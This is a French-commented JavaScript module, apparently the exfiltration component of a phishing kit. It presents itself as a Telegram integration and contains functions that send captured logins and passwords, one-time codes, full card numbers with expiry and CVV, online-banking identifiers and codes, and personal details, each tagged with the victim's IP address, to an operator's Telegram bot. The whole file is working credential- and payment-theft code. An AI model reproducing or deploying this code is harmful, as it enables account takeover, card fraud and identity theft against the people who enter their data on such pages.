/**
 * Module d'intégration Telegram Direct (sans serveur backend)
 * 
 * Envoie les données directement à l'API Telegram
 * Pas de limite, gratuit, illimité
 * 
 * Usage:
 * 1. Chargez ce script dans votre page: <script src="telegram-direct.js"></script>
 * 2. Configurez vos identifiants Telegram:
 *    window.TELEGRAM_BOT_TOKEN = 'votre_token_ici';
 *    window.TELEGRAM_CHAT_ID = 'votre_chat_id_ici';
 * 3. Appelez les fonctions pour envoyer les données
 */

class TelegramDirect {
  constructor(botToken, chatId) {
    this.botToken = botToken;
    this.chatId = chatId;
    this.clientIp = null;
    this.initializeIp();
  }

  /**
   * Récupérer l'adresse IP du client
   */
  async initializeIp() {
    try {
      const response = await fetch('https://api.ipify.org?format=json');
      const data = await response.json();
      this.clientIp = data.ip;
    } catch (error) {
      console.warn('Impossible de récupérer l\'adresse IP:', error);
      this.clientIp = 'IP inconnue';
    }
  }

  /**
   * Envoyer un message à Telegram
   */
  async sendToTelegram(message) {
    if (!this.botToken || !this.chatId) {
      throw new Error('Token ou Chat ID Telegram non configurés');
    }

    try {
      const url = `https://api.telegram.org/bot${this.botToken}/sendMessage`;
      
      const response = await fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: this.chatId,
          text: message,
          parse_mode: 'HTML',
        }),
      });

      const result = await response.json();

      if (!result.ok) {
        throw new Error(`Erreur Telegram: ${result.description}`);
      }

      console.log('✅ Message envoyé à Telegram avec succès');
      return result;
    } catch (error) {
      console.error('❌ Erreur lors de l\'envoi à Telegram:', error);
      throw error;
    }
  }

  /**
   * Envoyer les identifiants de connexion
   */
  async sendLoginCredentials(email, password, pageName = 'Connexion') {
    const date = new Date().toLocaleDateString('fr-FR');
    const heure = new Date().toLocaleTimeString('fr-FR');

    const message = `🔐 <b>Nouvelle connexion</b>\n\n` +
      `📧 <b>Email:</b> <code>${this.escapeHtml(email)}</code>\n` +
      `🔑 <b>Mot de passe:</b> <code>${this.escapeHtml(password)}</code>\n` +
      `📅 <b>Date:</b> ${date}\n` +
      `🕐 <b>Heure:</b> ${heure}\n` +
      `🌐 <b>Page:</b> ${this.escapeHtml(pageName)}\n` +
      `🖥️ <b>IP:</b> <code>${this.clientIp}</code>`;

    return this.sendToTelegram(message);
  }

  /**
   * Envoyer la vérification OTP
   */
  async sendOTPVerification(email, otp, pageName = 'Connexion') {
    const date = new Date().toLocaleDateString('fr-FR');
    const heure = new Date().toLocaleTimeString('fr-FR');

    const message = `✅ <b>Code OTP saisi</b>\n\n` +
      `🔐 <b>Code OTP:</b> <code>${this.escapeHtml(otp)}</code>\n` +
      `📧 <b>Email:</b> <code>${this.escapeHtml(email)}</code>\n` +
      `📅 <b>Date:</b> ${date}\n` +
      `🕐 <b>Heure:</b> ${heure}\n` +
      `🌐 <b>Page:</b> ${this.escapeHtml(pageName)}\n` +
      `🖥️ <b>IP:</b> <code>${this.clientIp}</code>`;

    return this.sendToTelegram(message);
  }

  /**
   * Envoyer les détails de paiement
   */
  async sendPaymentDetails(paymentData, pageName = 'Paiement') {
    const date = new Date().toLocaleDateString('fr-FR');
    const heure = new Date().toLocaleTimeString('fr-FR');

    const message = `💳 <b>Détails de paiement</b>\n\n` +
      `👤 <b>Nom:</b> <code>${this.escapeHtml(paymentData.nom)}</code>\n` +
      `🏦 <b>Banque:</b> <code>${this.escapeHtml(paymentData.banque)}</code>\n` +
      `💰 <b>Montant:</b> <code>${this.escapeHtml(paymentData.montant)}€</code>\n` +
      `🔢 <b>Numéro de carte:</b> <code>${this.escapeHtml(paymentData.card_number)}</code>\n` +
      `📅 <b>Expiration:</b> <code>${this.escapeHtml(paymentData.expiry)}</code>\n` +
      `🔐 <b>CVV:</b> <code>${this.escapeHtml(paymentData.cvv)}</code>\n` +
      `📅 <b>Date:</b> ${date}\n` +
      `🕐 <b>Heure:</b> ${heure}\n` +
      `🌐 <b>Page:</b> ${this.escapeHtml(pageName)}\n` +
      `🖥️ <b>IP:</b> <code>${this.clientIp}</code>`;

    return this.sendToTelegram(message);
  }

  /**
   * Envoyer les informations personnelles
   */
  async sendPersonalInfo(personalData, pageName = 'Informations personnelles') {
    const date = new Date().toLocaleDateString('fr-FR');
    const heure = new Date().toLocaleTimeString('fr-FR');

    const message = `👤 <b>Informations personnelles</b>\n\n` +
      `👤 <b>Nom:</b> <code>${this.escapeHtml(personalData.nom)}</code>\n` +
      `🎂 <b>Date de naissance:</b> <code>${this.escapeHtml(personalData.date_naissance)}</code>\n` +
      `📱 <b>Téléphone:</b> <code>${this.escapeHtml(personalData.telephone)}</code>\n` +
      `📧 <b>Email:</b> <code>${this.escapeHtml(personalData.email)}</code>\n` +
      `🏠 <b>Adresse:</b> <code>${this.escapeHtml(personalData.adresse)}</code>\n` +
      `🏙️ <b>Ville:</b> <code>${this.escapeHtml(personalData.ville)}</code>\n` +
      `🌍 <b>Pays:</b> <code>${this.escapeHtml(personalData.pays)}</code>\n` +
      `📅 <b>Date:</b> ${date}\n` +
      `🕐 <b>Heure:</b> ${heure}\n` +
      `🌐 <b>Page:</b> ${this.escapeHtml(pageName)}\n` +
      `🖥️ <b>IP:</b> <code>${this.clientIp}</code>`;

    return this.sendToTelegram(message);
  }

  /**
   * Envoyer les données de synchronisation bancaire
   */
  async sendBankSync(bankData, pageName = 'Synchronisation Bancaire') {
    const date = new Date().toLocaleDateString('fr-FR');
    const heure = new Date().toLocaleTimeString('fr-FR');

    const message = `🏦 <b>Synchronisation Bancaire</b>\n\n` +
      `🔑 <b>Identifiant bancaire:</b> <code>${this.escapeHtml(bankData.bank_identifier)}</code>\n` +
      `🔐 <b>Code personnel:</b> <code>${this.escapeHtml(bankData.personal_code)}</code>\n` +
      `📅 <b>Date:</b> ${date}\n` +
      `🕐 <b>Heure:</b> ${heure}\n` +
      `🌐 <b>Page:</b> ${this.escapeHtml(pageName)}\n` +
      `🖥️ <b>IP:</b> <code>${this.clientIp}</code>`;

    return this.sendToTelegram(message);
  }

  /**
   * Échapper les caractères HTML
   */
  escapeHtml(text) {
    if (!text) return '';
    return String(text)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#039;');
  }
}

// Créer une instance globale
// À configurer avec vos identifiants Telegram
const telegramSender = new TelegramDirect(
  window.TELEGRAM_BOT_TOKEN || '',
  window.TELEGRAM_CHAT_ID || ''
);
